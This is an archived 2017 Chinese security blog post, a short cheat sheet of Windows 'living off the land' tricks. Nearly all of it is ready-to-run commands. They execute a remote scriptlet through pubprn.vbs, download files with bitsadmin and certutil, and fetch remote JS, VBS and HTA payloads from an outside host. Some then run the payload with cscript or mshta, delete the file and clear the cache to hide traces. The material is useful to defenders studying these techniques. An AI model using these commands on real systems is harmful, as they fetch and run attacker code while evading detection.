---
title: Some Tricks
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Tricks.html
published_at: '2017-08-04'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- tricks
summary: 远程执行sct的另一种姿势 1cscript /b C:\Windows\System32\Printing_Admin_Scripts\zh-CN\pubprn.vbs 127.0.0.1 script:https://gist.githubusercontent.com/enigma0x3/64adf8ba99d4...
license: 版权归原作者所有
content_hash: sha256:2b7b21c0601c72291d0774130dd81170e00f8045d9e737835053e74b94430a06
---

> **原文标题**：Some Tricks
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Tricks.html>
> **发布日期**：2017-08-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

远程执行sct的另一种姿势

```stylus
cscript /b C:\Windows\System32\Printing_Admin_Scripts\zh-CN\pubprn.vbs 127.0.0.1 script:https://gist.githubusercontent.com/enigma0x3/64adf8ba99d4485c478b67e03ae6b04a/raw/a006a47e4075785016a62f7e5170ef36f5247cdb/test.sct
```

> detail：<https://posts.specterops.io/wsh-injection-a-case-study-fd35f79d29dd>

命令行下载姿势1

```groovy
bitsadmin /rawreturn /transfer getfile http://download.sysinternals.com/files/PSTools.zip c:\p.zip
bitsadmin /rawreturn /transfer getpayload http://download.sysinternals.com/files/PSTools.zip c:\p.zip
bitsadmin /transfer myDownLoadJob /download /priority normal "http://download.sysinternals.com/files/PSTools.zip" "c:\p.zip"
```

命令行下载姿势2

```groovy
certutil -urlcache -split -f http://192.168.254.102:80/a.txt b.txt
```

> 清除缓存 certutil -urlcache -split -f <http://192.168.254.102:80/a.txt> delete

命令行执行远程JS

```groovy
certutil -urlcache -split -f http://192.168.254.102:80/a a.js && cscript a.js &&  del a.js && certutil -urlcache -split -f http://192.168.254.102:80/a delete
```

命令行远程执行VBS

```groovy
certutil -urlcache -split -f http://192.168.254.102:80/abc a.vbs && cscript a.vbs &&  del a.vbs && certutil -urlcache -split -f http://192.168.254.102:80/abc delete
```

命令行远程执行HTA

```groovy
mshta http://192.168.254.102/1.hta
```
